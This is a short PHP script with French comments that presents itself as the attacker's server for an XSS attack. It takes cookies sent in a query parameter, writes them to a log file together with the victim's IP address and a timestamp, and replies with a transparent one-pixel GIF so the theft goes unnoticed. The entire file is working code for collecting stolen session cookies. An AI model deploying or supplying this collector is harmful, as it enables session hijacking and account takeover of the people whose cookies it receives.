<?php
// Poste de l'attaquant : enregistre tout cookie reçu via l'XSS.
$c  = $_GET['c'] ?? '';
$ip = $_SERVER['REMOTE_ADDR'] ?? '?';
if ($c !== '') {
    $ligne = date('Y-m-d H:i:s') . "  [$ip]  " . $c . "\n";
    file_put_contents(__DIR__ . '/cookies.log', $ligne, FILE_APPEND);
}
// Répond une image 1x1 transparente pour rester discret.
header('Content-Type: image/gif');
echo base64_decode('R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==');
